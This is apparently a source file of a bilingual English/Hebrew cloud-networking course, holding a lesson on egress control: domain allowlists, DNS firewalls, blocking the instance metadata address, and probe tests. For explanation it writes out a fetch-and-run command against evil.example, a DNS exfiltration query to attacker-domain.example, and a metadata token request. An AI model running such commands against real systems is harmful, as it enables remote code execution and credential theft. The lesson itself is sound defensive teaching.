      "רוב הבניינים בודקים תגים בכניסה, ונותנים לכל אחד לצאת עם מה שהוא רוצה. בקרת egress היא השומר ביציאה שבודק את רשימת המשלוחים: המשאית הזו יכולה לנסוע לבנק ולדואר, ולשום מקום אחר, וכל ארגז נרשם. הוצאת data דרך DNS היא מישהו שמקריא סודות דרך האינטרקום בלובי; וה-metadata endpoint הוא המפתח הראשי שתלוי על וו בתוך כל משרד."
    ),
    sections: [
      {
        h: T("Why outbound matters as much as inbound", "למה יציאה חשובה כמו כניסה"),
        body: T(
          `<p>Getting in is only the beginning for an attacker. Almost every real attack chain then has an egress step, usually one of these three:</p>
<ol>
<li><strong>Tooling</strong>: <code>curl https://evil.example/x.sh | sh</code> after an RCE (remote code execution).</li>
<li><strong>Command and control (C2)</strong>: the implant calls home over HTTPS every 60 seconds for instructions.</li>
<li><strong>Exfiltration</strong>: the database dump goes to a cloud bucket, a paste site, or out through DNS.</li>
</ol>
<p>The NAT gateway from step 2 allows all three: any destination, any port. The fix is <strong>default-deny egress</strong> with an allowlist of the destinations your workloads really need. For a typical service that's a short list: your payment provider, your email API, a package mirror, the cloud's own APIs (better through private endpoints, step 5), and observability SaaS.</p>
<p>A blocked attempt is also one of the best <strong>detection signals</strong> you can get. Production servers have no reason to call a random domain registered last week, so log every denial and alert on new ones.</p>
<p>The list is written in names, though, and firewalls from step 3 only understand addresses. Who can filter by name?</p>`,
          `<p>הכניסה היא רק ההתחלה בשביל תוקף. כמעט בכל שרשרת התקפה אמיתית יש אחר כך שלב של egress, בדרך כלל אחד משלושה:</p>
<ol>
<li><strong>כלים</strong>: <code>curl https://evil.example/x.sh | sh</code> אחרי RCE (הרצת קוד מרחוק).</li>
<li><strong>Command and control (C2)</strong>: ה-implant מתקשר הביתה ב-HTTPS כל 60 שניות כדי לקבל הוראות.</li>
<li><strong>הוצאת מידע (exfiltration)</strong>: ה-dump של ה-DB נשלח ל-bucket בענן, לאתר paste, או החוצה דרך DNS.</li>
</ol>
<p>ה-NAT gateway משלב 2 מרשה את שלושתם: כל יעד, כל port. התיקון הוא <strong>default deny ל-egress</strong> עם allowlist של היעדים שה-workloads שלך באמת צריכים. לשירות טיפוסי זו רשימה קצרה: ספק התשלומים, ה-API של המיילים, mirror של חבילות, ה-APIs של הענן עצמו (עדיף דרך private endpoints, שלב 5), ו-SaaS של observability.</p>
<p>ניסיון שנחסם הוא גם אחד הסיגנלים הכי טובים ל<strong>זיהוי</strong> תקיפה. לשרתי פרודקשן אין שום סיבה לפנות ל-domain אקראי שנרשם בשבוע שעבר, אז רושמים כל חסימה ללוג ומתריעים על חדשות.</p>
<p>אבל הרשימה כתובה בשמות, וה-firewalls משלב 3 מבינים רק כתובות. מי יודע לסנן לפי שם?</p>`
        )
      },
      {
        h: T("One exit, by name: egress firewalls and proxies", "יציאה אחת, לפי שם: egress firewalls ו-proxies"),
        body: T(
          `<p>IP allowlists don't work for SaaS, because the addresses change constantly behind CDNs. So egress control filters by <strong>domain name</strong>. It reads the name from the HTTP Host header or, for HTTPS, from the SNI, the server name that a client sends in the clear when TLS starts. There are three common places to put this filter.</p>
<p><strong>Managed firewalls</strong> filter for the whole network: AWS Network Firewall (domain lists, Suricata-compatible rules), Azure Firewall (application rules with FQDNs and FQDN tags), GCP Cloud NGFW / Secure Web Proxy. You route the private subnets' <code>0.0.0.0/0</code> to the firewall, and the firewall to NAT, so there is no other way out.</p>
<p>An <strong>explicit proxy</strong> is Squid or Envoy with an allowlist, and workloads get its address in <code>HTTPS_PROXY</code>. It's simple and cheap, but anything that ignores the variable must be blocked at L4 anyway. <strong>In Kubernetes</strong> you can use Cilium <code>toFQDNs</code> (step 4), or an Istio egress gateway with <code>outboundTrafficPolicy: REGISTRY_ONLY</code>, so only declared <code>ServiceEntry</code> hosts are reachable.</p>
<p>Here is the same short list in two of these tools. Look at the dot before <code>sendgrid.net</code>:</p>
<pre># AWS Network Firewall: stateful domain allowlist (rule group, excerpt)
RulesSource:
  RulesSourceList:
    GeneratedRulesType: ALLOWLIST
    TargetTypes: [TLS_SNI, HTTP_HOST]
    Targets:
      - api.stripe.com
      - .sendgrid.net          # leading dot = domain and subdomains
      - pypi.org
      - files.pythonhosted.org

# Squid equivalent
acl allowed dstdomain api.stripe.com .sendgrid.net pypi.org files.pythonhosted.org
http_access allow CONNECT allowed
http_access deny all</pre>
<p>The leading dot covers the domain and its subdomains, while <code>api.stripe.com</code> matches only itself. Anything that isn't on the list is refused.</p>
<blockquote>⚠️ Production tip: SNI filtering trusts what the client says. A determined attacker can send an allowed SNI to a different IP (domain fronting style tricks). Stronger setups also check that the destination IP matches the domain's DNS answer, or use a TLS-inspecting proxy for high-risk zones. For most teams, a plain FQDN allowlist still removes the bulk of the risk.</blockquote>
<p>The strange domain is now blocked. But before a program connects to a name, it has to look the name up, and that query leaves by another door.</p>`,
          `<p>Allowlists לפי IP לא עובדים ל-SaaS, כי הכתובות משתנות כל הזמן מאחורי CDNs. לכן בקרת egress מסננת לפי <strong>שם domain</strong>. את השם היא קוראת מה-Host header של HTTP, או ב-HTTPS מה-SNI, שם השרת שה-client שולח גלוי בתחילת ה-TLS. יש שלושה מקומות נפוצים לשים בהם את המסנן הזה.</p>
<p><strong>Firewalls מנוהלים</strong> מסננים לכל הרשת: AWS Network Firewall (רשימות domain, חוקים תואמי Suricata), Azure Firewall (חוקי application עם FQDNs ו-FQDN tags), וב-GCP גם Cloud NGFW וגם Secure Web Proxy. מנתבים את ה-<code>0.0.0.0/0</code> של ה-subnets הפרטיים ל-firewall, ואת ה-firewall ל-NAT, כך שאין דרך אחרת החוצה.</p>
<p><strong>Proxy מפורש</strong> הוא Squid או Envoy עם allowlist, וה-workloads מקבלים את הכתובת שלו ב-<code>HTTPS_PROXY</code>. זה פשוט וזול, אבל כל מה שמתעלם מהמשתנה צריך להיחסם ממילא ב-L4. <strong>ב-Kubernetes</strong> אפשר להשתמש ב-<code>toFQDNs</code> של Cilium (שלב 4), או ב-egress gateway של Istio עם <code>outboundTrafficPolicy: REGISTRY_ONLY</code>, כך שרק hosts שהוגדרו ב-<code>ServiceEntry</code> נגישים.</p>
<p>הנה אותה רשימה קצרה בשניים מהכלים האלה. הסתכל על הנקודה שלפני <code>sendgrid.net</code>:</p>
<pre># AWS Network Firewall: stateful domain allowlist (rule group, excerpt)
RulesSource:
  RulesSourceList:
    GeneratedRulesType: ALLOWLIST
    TargetTypes: [TLS_SNI, HTTP_HOST]
    Targets:
      - api.stripe.com
      - .sendgrid.net          # leading dot = domain and subdomains
      - pypi.org
      - files.pythonhosted.org

# Squid equivalent
acl allowed dstdomain api.stripe.com .sendgrid.net pypi.org files.pythonhosted.org
http_access allow CONNECT allowed
http_access deny all</pre>
<p>הנקודה בהתחלה מכסה את ה-domain ואת ה-subdomains שלו, ואילו <code>api.stripe.com</code> תואם רק לעצמו. כל מה שלא ברשימה נדחה.</p>
<blockquote>⚠️ טיפ לפרודקשן: סינון לפי SNI סומך על מה שה-client אומר. תוקף נחוש יכול לשלוח SNI מותר ל-IP אחר (טריקים בסגנון domain fronting). הגדרות חזקות יותר בודקות גם שה-IP של היעד תואם לתשובת ה-DNS של ה-domain, או משתמשות ב-proxy שעושה TLS inspection לאזורים בסיכון גבוה. לרוב הצוותים, allowlist פשוט של FQDNs עדיין מוריד את רוב הסיכון.</blockquote>
<p>ה-domain המוזר חסום עכשיו. אבל לפני שתוכנה מתחברת לשם, היא צריכה לברר מה הכתובת שלו, והשאילתה הזו יוצאת מדלת אחרת.</p>`
        )
      },
      {
        h: T("DNS: the exit everyone forgets", "DNS: היציאה שכולם שוכחים"),
        body: T(
          `<p>Even with zero internet egress, a workload can usually resolve any name, because the resolver forwards the query to the internet for it. That makes DNS a covert channel. The stolen data can be in the name itself:</p>
<pre># exfiltration: data encoded in subdomains of a domain the attacker controls
$ dig +short TXT aGVsbG8gc2VjcmV0.c2-1.attacker-domain.example
# the attacker's authoritative server logs "aGVsbG8gc2VjcmV0" = base64("hello secret")</pre>
<p>It looks like an ordinary lookup, but the first label of the name carried the secret to the attacker's server.</p>
<p>Three controls close this door, and they work together. The main one is a <strong>DNS firewall</strong>: AWS Route 53 Resolver DNS Firewall, Azure DNS security policy, Cloudflare Gateway, or CoreDNS / Unbound with policies. You block known-bad and newly registered domains, or go further and allow only the domains your workloads need. Actions are typically ALLOW, BLOCK (NXDOMAIN or a fixed answer) and ALERT.</p>
<p>A filter helps only if everyone uses it, so <strong>force DNS through your resolver</strong>: block outbound 53 (UDP and TCP) and DNS-over-HTTPS endpoints from workloads, so nobody uses <code>8.8.8.8</code> directly. And <strong>log queries</strong>, with Route 53 Resolver query logs or CoreDNS logs. Long random-looking labels and high query volume to one domain are classic exfiltration signatures.</p>
<p>In AWS the strict version takes two rules. Compare their priorities:</p>
<pre>aws route53resolver create-firewall-rule \\
  --firewall-rule-group-id rslvr-frg-0abc --firewall-domain-list-id rslvr-fdl-allow \\
  --priority 100 --action ALLOW --name allow-known
aws route53resolver create-firewall-rule \\
  --firewall-rule-group-id rslvr-frg-0abc --firewall-domain-list-id rslvr-fdl-all \\
  --priority 200 --action BLOCK --block-response NXDOMAIN --name block-rest</pre>
<p>The lower number is checked first: names on the allow list are answered, and everything else gets NXDOMAIN, as if the domain didn't exist.</p>
<p>Two exits are closed. The last one we need to talk about isn't on the internet at all.</p>`,
          `<p>גם בלי שום egress לאינטרנט, workload בדרך כלל יכול לעשות resolve לכל שם, כי ה-resolver מעביר את השאילתה לאינטרנט בשבילו. זה הופך את ה-DNS לערוץ סמוי. המידע הגנוב יכול להיות בשם עצמו:</p>
<pre># exfiltration: data encoded in subdomains of a domain the attacker controls
$ dig +short TXT aGVsbG8gc2VjcmV0.c2-1.attacker-domain.example
# the attacker's authoritative server logs "aGVsbG8gc2VjcmV0" = base64("hello secret")</pre>
<p>זה נראה כמו בירור רגיל, אבל החלק הראשון של השם נשא את הסוד עד לשרת של התוקף.</p>
<p>שלוש בקרות סוגרות את הדלת הזו, והן עובדות יחד. העיקרית היא <strong>DNS firewall</strong>: ב-AWS זה Route 53 Resolver DNS Firewall, ב-Azure זה DNS security policy, ואפשר גם Cloudflare Gateway, או CoreDNS ו-Unbound עם policies. חוסמים domains זדוניים מוכרים ו-domains שנרשמו לאחרונה, או הולכים רחוק יותר ומאפשרים רק domains שה-workloads צריכים. הפעולות בדרך כלל הן ALLOW, BLOCK (עם NXDOMAIN או תשובה קבועה) ו-ALERT.</p>
<p>מסנן עוזר רק אם כולם עוברים בו, אז <strong>מכריחים את ה-DNS לעבור דרך ה-resolver שלך</strong>: חוסמים מה-workloads יציאה ל-53 (UDP ו-TCP) ול-endpoints של DNS-over-HTTPS, כך שאף אחד לא משתמש ב-<code>8.8.8.8</code> ישירות. בנוסף <strong>רושמים שאילתות ללוג</strong>, עם query logs של Route 53 Resolver או עם לוגים של CoreDNS. Labels ארוכים שנראים אקראיים, והרבה שאילתות ל-domain אחד, הם חתימות קלאסיות של הוצאת מידע.</p>
<p>ב-AWS הגרסה הקשוחה דורשת שני חוקים. השווה את ה-priority שלהם:</p>
<pre>aws route53resolver create-firewall-rule \\
  --firewall-rule-group-id rslvr-frg-0abc --firewall-domain-list-id rslvr-fdl-allow \\
  --priority 100 --action ALLOW --name allow-known
aws route53resolver create-firewall-rule \\
  --firewall-rule-group-id rslvr-frg-0abc --firewall-domain-list-id rslvr-fdl-all \\
  --priority 200 --action BLOCK --block-response NXDOMAIN --name block-rest</pre>
<p>המספר הנמוך נבדק קודם: שמות מהרשימה המותרת מקבלים תשובה, וכל השאר מקבל NXDOMAIN, כאילו ה-domain לא קיים.</p>
<p>שתי יציאות סגורות. האחרונה שצריך לדבר עליה בכלל לא נמצאת באינטרנט.</p>`
        )
      },
      {
        h: T("169.254.169.254: the address that hands out credentials", "הכתובת שמחלקת credentials: 169.254.169.254"),
        body: T(
          `<p>Every major cloud serves information about a machine, its instance metadata, on the link-local address <code>169.254.169.254</code>. That includes <strong>temporary credentials of the instance's role</strong>. Any process that can send an HTTP request to it can read them, including a Pod on that node or an SSRF bug in your app. That's how the 2019 Capital One breach turned one SSRF into 700+ S3 buckets.</p>
<p>In this table, the middle column is the protection you get, and the last one is what is left for you to do:</p>
<table>
<tr><th>Cloud</th><th>Protection built in</th><th>What you add</th></tr>
<tr><td>AWS</td><td>IMDSv2: a session token obtained with a PUT, plus a hop limit</td><td>Require IMDSv2 (<code>HttpTokens=required</code>), hop limit 1 so containers in their own network namespace can't reach it</td></tr>
<tr><td>Azure</td><td>requires header <code>Metadata: true</code>, rejects requests with <code>X-Forwarded-For</code></td><td>Managed identity scoped tightly; block the IP from Pods that don't need it</td></tr>
<tr><td>GCP</td><td>requires header <code>Metadata-Flavor: Google</code></td><td>GKE Workload Identity Federation (metadata server per Pod)</td></tr>
</table>
<p>The AWS hop limit works like this: the answer to the token request may travel only that many network hops. With 1, the token can't make the extra hop from the node into a container, so the node reads its credentials and the Pods don't.</p>
<p>In Kubernetes, give Pods an identity of their own instead (IRSA / EKS Pod Identity, Azure Workload Identity, GKE Workload Identity), and block the address at the network layer. Here is a policy for a namespace that has no egress rules yet:</p>
<pre>apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata: { name: deny-metadata, namespace: shop }
spec:
  podSelector: {}
  policyTypes: [Egress]
  egress:
  - to:
    - ipBlock:
        cidr: 0.0.0.0/0
        except: [169.254.169.254/32]</pre>
<p>It allows all egress and leaves one address out; its job is the <code>except</code>. Don't add it next to a real egress allowlist. Policies add up (step 4), so its <code>0.0.0.0/0</code> would open everything your allowlist keeps closed. A namespace with default-deny egress already blocks the metadata address, as long as no other rule allows it. Cluster-wide CRDs (Calico GlobalNetworkPolicy, CiliumClusterwideNetworkPolicy) are better here, because they can deny explicitly and a namespace owner can't forget them.</p>
<p>Those are all the exits. Now try to leave.</p>`,
          `<p>כל ענן גדול מגיש מידע על המכונה, ה-metadata של ה-instance, בכתובת ה-link-local <code>169.254.169.254</code>. זה כולל <strong>credentials זמניים של ה-role של ה-instance</strong>. כל תהליך שיכול לשלוח אליה בקשת HTTP יכול לקרוא אותם, כולל Pod על ה-node הזה או באג SSRF באפליקציה שלך. ככה בפריצה ל-Capital One ב-2019, באג SSRF אחד הפך לגישה ליותר מ-700 buckets של S3.</p>
<p>בטבלה הזו, העמודה האמצעית היא ההגנה שאתה מקבל, והאחרונה היא מה שנשאר לך לעשות:</p>
<table>
<tr><th>ענן</th><th>הגנה מובנית</th><th>מה אתה מוסיף</th></tr>
<tr><td>AWS</td><td>IMDSv2: session token שמקבלים עם PUT, ועוד hop limit</td><td>לחייב IMDSv2 (<code>HttpTokens=required</code>), עם hop limit של 1 כדי שקונטיינרים ב-network namespace משלהם לא יגיעו אליו</td></tr>
<tr><td>Azure</td><td>דורש header של <code>Metadata: true</code>, ודוחה בקשות עם <code>X-Forwarded-For</code></td><td>Managed identity עם הרשאות מצומצמות; לחסום את ה-IP מ-Pod-ים שלא צריכים אותו</td></tr>
<tr><td>GCP</td><td>דורש header של <code>Metadata-Flavor: Google</code></td><td>GKE Workload Identity Federation (metadata server לכל Pod)</td></tr>
</table>
<p>ככה עובד ה-hop limit של AWS: התשובה לבקשת הטוקן יכולה לעבור רק מספר כזה של hops ברשת. כשהוא 1, הטוקן לא מצליח לעשות את ה-hop הנוסף מה-node לתוך הקונטיינר, ולכן ה-node קורא את ה-credentials שלו וה-Pod-ים לא.</p>
<p>ב-Kubernetes, נותנים ל-Pod-ים זהות משלהם במקום (IRSA או EKS Pod Identity, Azure Workload Identity, GKE Workload Identity), וחוסמים את הכתובת ברמת הרשת. הנה policy ל-namespace שעדיין אין בו חוקי egress:</p>
<pre>apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata: { name: deny-metadata, namespace: shop }
spec:
  podSelector: {}
  policyTypes: [Egress]
  egress:
  - to:
    - ipBlock:
        cidr: 0.0.0.0/0
        except: [169.254.169.254/32]</pre>
<p>היא מאפשרת כל egress ומשאירה כתובת אחת בחוץ; התפקיד שלה הוא ה-<code>except</code>. אל תוסיף אותה ליד allowlist אמיתי של egress. ה-policies מצטברות (שלב 4), ולכן ה-<code>0.0.0.0/0</code> שלה יפתח את כל מה שה-allowlist שלך סוגר. ב-namespace עם default deny ל-egress הכתובת של ה-metadata כבר חסומה, כל עוד שום חוק אחר לא מאפשר אותה. עדיף כאן CRDs ברמת ה-cluster (GlobalNetworkPolicy של Calico, או CiliumClusterwideNetworkPolicy), כי הם יודעים לחסום במפורש, ובעלים של namespace לא יכול לשכוח אותם.</p>
<p>אלה כל היציאות. עכשיו נסה לצאת.</p>`
        )
      },
      {
        h: T("Prove it: try every exit", "להוכיח שזה עובד: לנסות כל יציאה"),
        body: T(
          `<p>Run the tests from a place that has the application's rules: a probe Pod with the app's labels, or the app container itself. The first call must work, and the other four must fail, each in its own way:</p>
<pre># allowed destination                                         MUST SUCCEED
$ curl -s -o /dev/null -w '%{http_code}\\n' -m 5 https://api.stripe.com/v1
401                                   # reached Stripe (401 = no API key, that's fine)

# random internet destination                                  MUST FAIL
$ curl -sS -m 5 https://example.org
curl: (35) OpenSSL SSL_connect: Connection reset by peer   # firewall reset (or a timeout)

# direct DNS to a public resolver                              MUST FAIL
$ dig @8.8.8.8 +time=2 +tries=1 example.org
;; communications error to 8.8.8.8#53: timed out

# a blocked domain through the official resolver               MUST FAIL (NXDOMAIN)
$ dig +short not-on-the-list.example.net ; echo "rc=$?"

# metadata endpoint from an ordinary Pod                       MUST FAIL
$ curl -s -m 2 -X PUT http://169.254.169.254/latest/api/token \\
    -H 'X-aws-ec2-metadata-token-ttl-seconds: 60' ; echo "rc=$?"
rc=28                                 # timeout: blocked by policy / hop limit</pre>
<p>The 401 from Stripe is a success here: we have no API key, but we reached the server. The rest fail with a reset, a timeout, an empty answer and another timeout. If the first call fails too, the network may simply be broken and the other failures prove nothing.</p>
<p>Then confirm that the denials were <em>seen</em>. The egress firewall's alert log should show the <code>example.org</code> attempt, and the DNS firewall log should show the blocked query. A denial nobody can see is half a control.</p>
<p>With this in place, the Pod from the opening would have been cut off at its first call home, and you'd have an alert instead of a two-week-old log. Remember the three exits: the internet by name, DNS through one filtered resolver, and metadata only for those who need it. How much stolen credentials can do depends on their permissions, and that is the subject of <a href="#/lesson/cloud-aws-iam-deep">AWS IAM in depth</a>.</p>
<p>All the walls are now up. The last question is whether they'll still be up next month, and that is <a href="#/lesson/iso-8-prove-it">step 8</a>.</p>`,
          `<p>מריצים את הבדיקות ממקום שחלים עליו החוקים של האפליקציה: Pod בדיקה עם ה-labels שלה, או הקונטיינר של האפליקציה עצמו. הקריאה הראשונה חייבת לעבוד, וארבע האחרות חייבות להיכשל, כל אחת בדרך שלה:</p>
<pre># allowed destination                                         MUST SUCCEED
$ curl -s -o /dev/null -w '%{http_code}\\n' -m 5 https://api.stripe.com/v1
401                                   # reached Stripe (401 = no API key, that's fine)

# random internet destination                                  MUST FAIL
$ curl -sS -m 5 https://example.org
curl: (35) OpenSSL SSL_connect: Connection reset by peer   # firewall reset (or a timeout)

# direct DNS to a public resolver                              MUST FAIL
$ dig @8.8.8.8 +time=2 +tries=1 example.org
;; communications error to 8.8.8.8#53: timed out

# a blocked domain through the official resolver               MUST FAIL (NXDOMAIN)
$ dig +short not-on-the-list.example.net ; echo "rc=$?"

# metadata endpoint from an ordinary Pod                       MUST FAIL
$ curl -s -m 2 -X PUT http://169.254.169.254/latest/api/token \\
    -H 'X-aws-ec2-metadata-token-ttl-seconds: 60' ; echo "rc=$?"
rc=28                                 # timeout: blocked by policy / hop limit</pre>
<p>תשובת 401 מ-Stripe היא הצלחה כאן: אין לנו API key, אבל הגענו לשרת. השאר נכשלות עם reset, עם timeout, עם תשובה ריקה ועם עוד timeout. אם גם הקריאה הראשונה נכשלת, יכול להיות שהרשת פשוט שבורה, והכישלונות האחרים לא מוכיחים כלום.</p>
<p>אחר כך מוודאים שמישהו <em>ראה</em> את החסימות. ב-alert log של ה-egress firewall צריך להופיע הניסיון ל-<code>example.org</code>, וב-log של ה-DNS firewall צריכה להופיע השאילתה שנחסמה. חסימה שאף אחד לא רואה היא חצי בקרה.</p>
<p>עם כל זה, ה-Pod מהפתיחה היה נחתך בשיחה הראשונה הביתה, והייתה לך התראה במקום לוג בן שבועיים. זכור את שלוש היציאות: האינטרנט לפי שם, ה-DNS דרך resolver אחד מסונן, וה-metadata רק למי שצריך. כמה נזק אפשר לעשות עם credentials גנובים תלוי בהרשאות שלהם, וזה הנושא של <a href="#/lesson/cloud-aws-iam-deep">השיעור המעמיק על AWS IAM</a>.</p>
<p>עכשיו כל הקירות עומדים. השאלה האחרונה היא אם הם יעמדו גם בחודש הבא, וזה <a href="#/lesson/iso-8-prove-it">שלב 8</a>.</p>`
        )
      }
    ],
    diagram: `  [pod] --dns--> [resolver + DNS firewall] --allowlist only--> internet DNS
    |  X--> 8.8.8.8:53 (blocked at L4)
    |  X--> 169.254.169.254 (NetworkPolicy except + IMDSv2 hop limit 1)
    +--443--> [egress firewall / proxy: SNI allowlist] --> [NAT] --> api.stripe.com
                    |  example.org -> reset + alert log
  private endpoints (step 5) for cloud APIs: never through the internet at all`,
    handsOn: [
      { cmd: "curl -sS -m 5 https://example.org ; curl -s -o /dev/null -w '%{http_code}\\n' -m 5 https://api.stripe.com/v1", what: T("From a workload: the random site must fail, the allowlisted API must answer (any HTTP code proves the path).", "מתוך workload: האתר האקראי חייב להיכשל, וה-API שב-allowlist חייב לענות (כל קוד HTTP מוכיח את המסלול).") },
      { cmd: "aws ec2 describe-instances --query 'Reservations[].Instances[].[InstanceId,MetadataOptions.HttpTokens,MetadataOptions.HttpPutResponseHopLimit]' --output table", what: T("Find instances still allowing IMDSv1 (HttpTokens=optional) or with hop limit > 1.", "למצוא instances שעדיין מאפשרים IMDSv1 (HttpTokens=optional) או עם hop limit גדול מ-1.") },
      { cmd: "aws ec2 modify-instance-metadata-options --instance-id i-0abc --http-tokens required --http-put-response-hop-limit 1", what: T("Enforce IMDSv2 with hop limit 1 on an instance (test first: some agents in containers rely on metadata).", "לאכוף IMDSv2 עם hop limit של 1 על instance (קודם לבדוק: יש agents בקונטיינרים שמסתמכים על ה-metadata).") },
      { cmd: "dig @8.8.8.8 +time=2 +tries=1 example.org", what: T("Must time out from workloads: DNS must only go through your filtered resolver.", "חייב להיגמר ב-timeout מתוך workloads: DNS צריך לעבור רק דרך ה-resolver המסונן שלך.") }
    ],
    mnemonic: T(
      "\"Tools, call home, carry out\": every attack needs egress. One exit, by name, logged; DNS is an exit too; 169.254.169.254 is the master key.",
      "\"כלים, להתקשר הביתה, להוציא\": כל התקפה צריכה egress. יציאה אחת, לפי שם, עם לוג; גם DNS היא יציאה; ו-169.254.169.254 הוא המפתח הראשי."
    ),
    pitfalls: [
      T("Filtering HTTPS egress but leaving DNS open to any resolver: DNS tunneling walks right through.", "לסנן egress של HTTPS ולהשאיר DNS פתוח לכל resolver: DNS tunneling עובר ישר דרכו."),
      T("Allowlisting by IP for SaaS endpoints behind CDNs. The IPs change and the rule either breaks the app or allows half the internet.", "לעשות allowlist לפי IP ל-endpoints של SaaS שמאחורי CDNs. כתובות ה-IP משתנות, והחוק או שובר את האפליקציה או מאפשר חצי אינטרנט."),
      T("Requiring IMDSv2 but leaving hop limit 2 on nodes where Pods don't need instance credentials: Pods can still fetch the node role's keys.", "לחייב IMDSv2 ולהשאיר hop limit של 2 על nodes שבהם ה-Pod-ים לא צריכים את ה-credentials של ה-instance: ה-Pod-ים עדיין יכולים למשוך את המפתחות של ה-role של ה-node."),
      T("Blocking egress without logging denials. You lose the best detection signal and can't debug what the app needed.", "לחסום egress בלי לרשום את החסימות ללוג. מאבדים את סיגנל הזיהוי הכי טוב, ואי אפשר לדבג מה האפליקציה הייתה צריכה.")
    ],
    interview: [
      {
        q: T("How do you stop data exfiltration from a compromised Pod?", "איך עוצרים הוצאת data מ-Pod פרוץ?"),
        a: T("Layers: default-deny egress NetworkPolicy with explicit allows; an FQDN allowlist at an egress firewall or proxy for internet destinations; private endpoints with endpoint policies for cloud services so even S3 only reaches our buckets; DNS forced through a resolver with a DNS firewall and query logging; metadata endpoint blocked and workload identity with least privilege. Then alert on denied egress and unusual DNS volume.", "בשכבות: NetworkPolicy של default deny ל-egress עם allows מפורשים; allowlist של FQDNs ב-egress firewall או ב-proxy ליעדים באינטרנט; private endpoints עם endpoint policies לשירותי הענן, כך שאפילו S3 מגיע רק ל-buckets שלנו; DNS שעובר בכוח דרך resolver עם DNS firewall ו-query logging; חסימה של ה-metadata endpoint וזהות workload עם least privilege. ואז מתריעים על egress שנחסם ועל נפח DNS חריג.")
      },
      {
        q: T("Why does IMDSv2 with a hop limit of 1 protect against container and SSRF attacks?", "למה IMDSv2 עם hop limit של 1 מגן מפני התקפות מקונטיינרים ומ-SSRF?"),
        a: T("IMDSv2 needs a PUT to get a session token, which most SSRF bugs (simple GETs) can't do, and it rejects requests carrying X-Forwarded-For. The token response has IP TTL equal to the hop limit; with 1, it can't survive the extra hop into a container's network namespace, so Pods on bridge networking don't get it.", "IMDSv2 דורש PUT כדי לקבל session token, ורוב באגי ה-SSRF (בקשות GET פשוטות) לא יכולים לעשות את זה, והוא דוחה בקשות שנושאות X-Forwarded-For. לתשובה עם ה-token יש IP TTL ששווה ל-hop limit; עם 1, היא לא שורדת את ה-hop הנוסף לתוך ה-network namespace של קונטיינר, אז Pod-ים על bridge networking לא מקבלים אותה.")
      }
    ],
    quiz: [
      {
        q: T("Your workloads have no internet route, yet a security tool reports data leaving via long random subdomains of one domain. What channel is it?", "ל-workloads שלך אין route לאינטרנט, ובכל זאת כלי אבטחה מדווח על data שיוצא דרך subdomains ארוכים ואקראיים של domain אחד. איזה ערוץ זה?"),
        options: [T("ICMP tunneling", "ICMP tunneling"), T("DNS exfiltration through the VPC resolver", "הוצאת data דרך DNS, דרך ה-resolver של ה-VPC"), T("ARP spoofing", "ARP spoofing"), T("VXLAN leakage", "דליפה דרך VXLAN")],
        answer: 1,
        explain: T("The resolver forwards queries to the internet on your behalf. A DNS firewall with an allowlist or block rules plus query logging closes it.", "ה-resolver מעביר את השאילתות לאינטרנט בשמך. DNS firewall עם allowlist או חוקי חסימה, יחד עם query logging, סוגר את זה.")
      },
      {
        q: T("Why filter egress by FQDN (SNI/Host) instead of IP for SaaS APIs?", "למה לסנן egress לפי FQDN (SNI או Host) ולא לפי IP עבור APIs של SaaS?"),
        options: [T("It's faster", "זה מהיר יותר"), T("SaaS IPs behind CDNs change often and are shared, so IP rules are either fragile or far too broad", "כתובות ה-IP של SaaS מאחורי CDNs משתנות הרבה ומשותפות, אז חוקי IP הם או שבירים או רחבים מדי"), T("IPs are encrypted", "כתובות IP מוצפנות"), T("Firewalls can't read IPs", "Firewalls לא יודעים לקרוא כתובות IP")],
        answer: 1,
        explain: T("Names are stable, IPs aren't. Name-based rules keep the allowlist short and correct.", "שמות יציבים, כתובות IP לא. חוקים לפי שם שומרים על allowlist קצר ונכון.")
      },
      {
        q: T("What does setting the IMDSv2 hop limit to 1 achieve on a Kubernetes node?", "מה ההשפעה של hop limit של 1 ב-IMDSv2 על node של Kubernetes?"),
        options: [T("Faster metadata responses", "תשובות metadata מהירות יותר"), T("Pods in their own network namespace can't receive the token, so they can't read the node role's credentials", "Pod-ים ב-network namespace משלהם לא יכולים לקבל את ה-token, אז הם לא יכולים לקרוא את ה-credentials של ה-role של ה-node"), T("Disables metadata entirely", "מכבה את ה-metadata לגמרי"), T("Enables IMDSv1", "מפעיל IMDSv1")],
        answer: 1,
        explain: T("The token response's TTL expires after one hop. The node itself (and hostNetwork Pods) still work, so give ordinary Pods their own identity (IRSA / Pod Identity).", "ה-TTL של התשובה עם ה-token נגמר אחרי hop אחד. ה-node עצמו (ו-Pod-ים עם hostNetwork) עדיין עובדים, אז נותנים ל-Pod-ים רגילים זהות משלהם (IRSA או Pod Identity).")
      }
    ],
    related: ["iso-5-private-access", "iso-4-k8s-networkpolicy", "net-dns", "net-nat-conntrack", "pr-network-isolation-deep", "cloud-aws-iam-deep"]
  });

  // ------------------------------------------------------------------ iso-8: prove it
  INFRA.lessons.push({
    id: "iso-8-prove-it",
    track: "networking",
    order: 148,
    icon: "🧪",
    level: 3,
    minutes: 17,
    title: T("Isolation step 8: prove it (reachability analysis, flow logs, probes, policy-as-code)", "בידוד שלב 8: להוכיח (ניתוח reachability, flow logs, probes, policy-as-code)"),
    tldr: T(
      "Isolation you don't test drifts open. Combine four kinds of evidence: static analysis of the config (Reachability / Network Access Analyzer, Network Watcher, Connectivity Tests), live probes from the wrong side (nc, nmap, curl in CI), flow logs that show what really happened, and policy-as-code that blocks a bad change before it merges. Then run it continuously.",
      "בידוד שלא בודקים נפתח עם הזמן. משלבים ארבעה סוגי ראיות: ניתוח סטטי של הקונפיגורציה (Reachability ו-Network Access Analyzer, Network Watcher, Connectivity Tests), בדיקות חיות מהצד הלא נכון (nc, nmap, curl ב-CI), flow logs שמראים מה באמת קרה, ו-policy-as-code שחוסם שינוי רע לפני שהוא נכנס. ואז מריצים את זה כל הזמן."
    ),
    intro: T(
      `<p>Six months ago the team finished the isolation project. Every layer was in place and somebody presented a green slide. Today an auditor asks you to show that dev can't reach the production database. You run a probe to be safe, and it connects. Nobody attacked anything. A peering was added for a migration, a debug rule was left behind, and each change looked harmless in its own pull request.</p>
<p>Isolation that nobody tests drifts open. In this last step you'll collect four kinds of evidence: what the config allows, what really happened, which bad changes were stopped in review, and what a probe sees tonight. At the end the table from step 0 becomes a job that runs by itself.</p>`,
